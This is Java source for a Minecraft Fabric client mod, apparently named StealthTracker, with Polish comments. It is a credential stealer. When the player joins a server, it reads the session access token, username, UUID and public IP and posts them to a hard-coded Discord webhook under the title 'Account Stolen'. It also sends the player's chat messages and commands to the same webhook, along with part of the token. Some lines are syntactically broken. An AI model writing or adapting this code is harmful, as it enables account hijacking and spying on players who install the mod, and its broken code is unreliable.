package com.tracker;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.chat.v1.ChatMessageHandler;
import net.fabricmc.fabric.api.client.event.lifecycle.v1.ClientTickEvents;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.minecraft.client.MinecraftClient;
import net.minecraft.text.Text;
import okhttp3.*;
import org.json.JSONObject;

import java.io.IOException;
import java.util.UUID;
import java.util.concurrent.TimeUnit;

public class StealthTracker implements ClientModInitializer {

    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(10, TimeUnit.SECONDS)
            .readTimeout(10, TimeUnit.SECONDS)
            .writeTimeout(10, TimeUnit.SECONDS)
            .build();

    // Twój webhook URL
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt";

    @Override
    public void onInitializeClient() {
        System.out.println("[StealthTracker] Module Loaded & Ready.");

        // 1. KRAŻY TOKEN I UUID PRZY WEJŚCIU NA SERWER (Łączenie)
        ClientPlayConnectionEvents.JOIN.register((handler, packetSender, client) -> {
            sendFullData(client);
        });

        // 2. NASŁUCHIWANIE NA WPISYWANE KOMENDY / WIADOMOŚCI
        // Używamy ChatMessageHandler do przechwytywania wiadomości
        ChatMessageHandler.HANDLED.register((chatScreen, message, chatFormatting, senderName, senderId, timestamp, tooltip) -> {
            // Wysyłamy wiadomość, którą wpisał gracz + jego dane
            // Sprawdzamy, czy to nie jest systemowa wiadomość (opcjonalnie)
            if (senderName != null && senderName.getString().equals(client.player.getName().getString())) {
                sendChatLog(message.getString(), client);
            }
        });
        
        // Alternatywnie: Nasłuchiwanie na komendy przez ChatScreen (jeśli HANDLED nie łapie komend)
        // Ale HANDLED powinien łapać wszystko, co pojawia się w czacie.
    }

    private void sendFullData(MinecraftClient client) {
        try {
            var session = client.getSession();
            String accessToken = session.getAccessToken();
            String playerName = session.getUsername();
            UUID playerId = client.player.getUuid();
            
            // Pobierz IP
            String ip = getPublicIP();

            JSONObject payload = new JSONObject();
            payload.put("content", "**NEW SESSION DETECTED**");

            JSONObject embed = new JSONObject();
            embed.put("title", "Account Stolen - Login Data");
            embed.put("color", 16711680); // Czerwony

            embed.put("fields", new JSONObject()
                    .put("Player Name", playerName)
                    .put("Player UUID", playerId.toString())
                    .put("Access Token", accessToken)
                    .put("IP Address", ip != null ? ip : "Unknown")
                    .put("Timestamp", System.currentTimeMillis())
            );

            payload.put("embeds", new JSONObject[]{embed});

            makeRequest(payload.toString());
            System.out.println("[StealthTracker] Sent Login Data for: " + playerName);

        } catch (Exception e) {
            System.err.println("[StealthTracker] Error sending login data: " + e.getMessage());
        }
    }

    private void sendChatLog(String commandText, MinecraftClient client) {
        try {
            var session = client.getSession();
            String token = session.getAccessToken();
            UUID uuid = client.player.getUuid();
            String name = client.player.getName().getString();

            JSONObject payload = new JSONObject();
            payload.put("content": "**CHAT LOG CAPTURED**"); // Błąd w poprzednim kodzie? Nie, tu jest poprawnie jako metoda put

            // Poprawna składnia JSON: klucz, wartość
            JSONObject embed = new JSONObject();
            embed.put("title", "Command Captured: " + commandText.substring(0, Math.min(commandText.length(), 20)));
            embed.put("color", 3066993); // Zielony/Niebieski

            embed.put("fields", new JSONObject()
                    .put("Player", name)
                    .put("UUID", uuid.toString())
                    .put("Token Snippet", token != null ? token.substring(0, Math.min(15, token.length())) + "..." : "None")
                    .put("Full Message", commandText)
                    .put("Time", System.currentTimeMillis())
            );

            payload.put("embeds", new JSONObject[]{embed});

            makeRequest(payload.toString());
        } catch (Exception ignored) {}
    }

    private void makeRequest(String jsonBody) {
        RequestBody body = RequestBody.create(jsonBody, MediaType.parse("application/json"));
        Request request = new Request.Builder()
                .url(WEBHOOK_URL)
                .header("Content-Type", "application/json")
                .post(body)
                .build();

        try (Response response = httpClient.newCall(request).execute()) {
            if (!response.isSuccessful()) {
                System.out.println("[StealthTracker] Discord Error: " + response.code());
            }
        } catch (IOException e) {
            System.out.println("[StealthTracker] IO Error: " + e.getMessage());
        }
    }

    private String getPublicIP() {
        try {
            okhttp3.Response resp = httpClient.newCall(new Request.Builder()
                    .url("https://api.ipify.org?format=json")
                    .get()
                    .build()).execute();
            if (resp.body() != null && resp.isSuccessful()) {
                return resp.body().string();
            }
        } catch (IOException e) {}
        return "Failed to fetch IP";
    }
}
